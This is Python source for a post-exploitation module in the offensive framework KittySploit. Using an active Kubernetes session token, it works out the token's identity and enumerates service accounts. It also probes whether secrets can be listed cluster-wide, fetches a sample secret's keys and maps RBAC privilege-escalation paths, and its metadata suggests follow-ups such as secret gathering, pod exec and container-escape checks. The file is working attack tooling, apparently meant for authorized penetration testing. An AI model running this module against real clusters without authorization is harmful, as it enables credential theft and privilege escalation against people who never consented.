#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
End-to-end token privilege analysis: identity (SA), secrets reachability, RBAC privesc.
"""

from __future__ import annotations

import json

from kittysploit import *
from lib.protocols.kubernetes.kubernetes_session_mixin import KubernetesSessionMixin
from lib.protocols.kubernetes.privesc_analyzer import K8sPrivescAnalyzer


class Module(Post, KubernetesSessionMixin):
    __info__ = {
        "name": "Kubernetes Token Privilege Analysis",
        "description": (
            "Chains whoami-style identity, ServiceAccount enumeration, secret list probe, "
            "and RBAC privesc paths for the active Kubernetes session token."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.KUBERNETES,
        "tags": ["kubernetes", "k8s", "rbac", "secrets", "serviceaccount", "analyze"],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "produces": ["risk_signals", "credentials", "k8s_privesc_paths"],
            "chain": {
                "consumes_capabilities": ["kubernetes_api", "cloud_identity"],
                "suggested_followups": [
                    "post/kubernetes/gather/secrets",
                    "post/kubernetes/manage/exec_pod",
                    "post/kubernetes/analyze/rbac_privesc",
                    "post/shell/linux/gather/detect_docker",
                    "post/shell/linux/gather/container_escape_check",
                    "post/shell/linux/gather/hardening_audit",
                ],
            },
        },
    }

    namespace = OptString("", "Namespace for checks", False)
    all_namespaces_secrets = OptBool(False, "Try cluster-wide secret list", False)
    list_service_accounts = OptBool(True, "List service accounts in namespace", False)
    decode_secret_sample = OptBool(False, "Fetch one readable secret (masked output)", False)
    use_access_review = OptBool(True, "Confirm RBAC via SelfSubjectAccessReview", False)
    export_json = OptString("", "Export combined report JSON", False)

    def check(self):
        try:
            self.open_kubernetes()
            return True
        except Exception as exc:
            print_error(str(exc))
            return False

    def run(self):
        client = self.open_kubernetes()
        ns = self.k8s_namespace(str(self.namespace or ""))
        analyzer = K8sPrivescAnalyzer()

        print_info("=" * 80)
        print_status("Kubernetes token privesc chain")

        privesc = analyzer.analyze(client, ns, use_access_review=bool(self.use_access_review))
        whoami = privesc.get("whoami") or {}
        username = whoami.get("username") or "unknown"
        print_success(f"Identity: {username}")
        print_info(f"  namespace : {ns}")
        print_info(f"  uid       : {whoami.get('uid') or 'n/a'}")

        sa_rows = []
        if self.list_service_accounts:
            result = client.list_service_accounts(ns)
            if result.ok:
                items = (result.body or {}).get("items") or []
                sa_rows = [
                    {
                        "name": (item.get("metadata") or {}).get("name"),
                        "secrets": len((item.get("secrets") or [])),
                    }
                    for item in items[:50]
                ]
                print_status(f"ServiceAccounts in {ns}: {len(items)}")
                for row in sa_rows[:15]:
                    print_info(f"  SA {row['name']} (legacy secrets refs: {row['secrets']})")
            else:
                print_warning(f"Cannot list serviceaccounts: HTTP {result.status_code}")

        secrets_summary = {"readable": False, "count": 0, "sample": ""}
        secret_ns = "" if self.all_namespaces_secrets else ns
        sec_list = client.list_secrets(namespace=secret_ns or ns, all_namespaces=self.all_namespaces_secrets)
        if sec_list.ok:
            items = (sec_list.body or {}).get("items") or []
            secrets_summary["readable"] = True
            secrets_summary["count"] = len(items)
            print_warning(f"Secrets list allowed — {len(items)} secret(s)")
            if self.decode_secret_sample and items:
                name = (items[0].get("metadata") or {}).get("name")
                meta_ns = (items[0].get("metadata") or {}).get("namespace") or ns
                one = client.get_secret(name, namespace=meta_ns)
                if one.ok and isinstance(one.body, dict):
                    data = one.body.get("data") or {}
                    keys = list(data.keys())[:8]
                    secrets_summary["sample"] = name
                    print_info(f"  sample secret {meta_ns}/{name} keys: {', '.join(keys)}")
        else:
            print_info(f"Secrets list denied or empty (HTTP {sec_list.status_code})")

        paths = privesc.get("paths") or []
        for path in paths:
            print_warning(f"[{path.get('severity')}] {path.get('name')} — {path.get('impact')}")

        report = {
            "username": username,
            "namespace": ns,
            "whoami": whoami,
            "service_accounts": sa_rows,
            "secrets": secrets_summary,
            "rbac_privesc": privesc,
        }

        if self.export_json:
            relpath = str(self.export_json).lstrip("/")
            if self.write_out_dir(relpath, json.dumps(report, indent=2), quiet=True):
                print_success(f"Exported to {self.output_dir_path(relpath)}")

        session = self._resolve_session()
        if session:
            data = dict(session.data or {})
            data["token_privesc"] = report
            session.data = data

        critical = [p for p in paths if p.get("severity") == "CRITICAL"]
        report["critical_paths"] = len(critical)
        return self.module_result(success=True, data=report)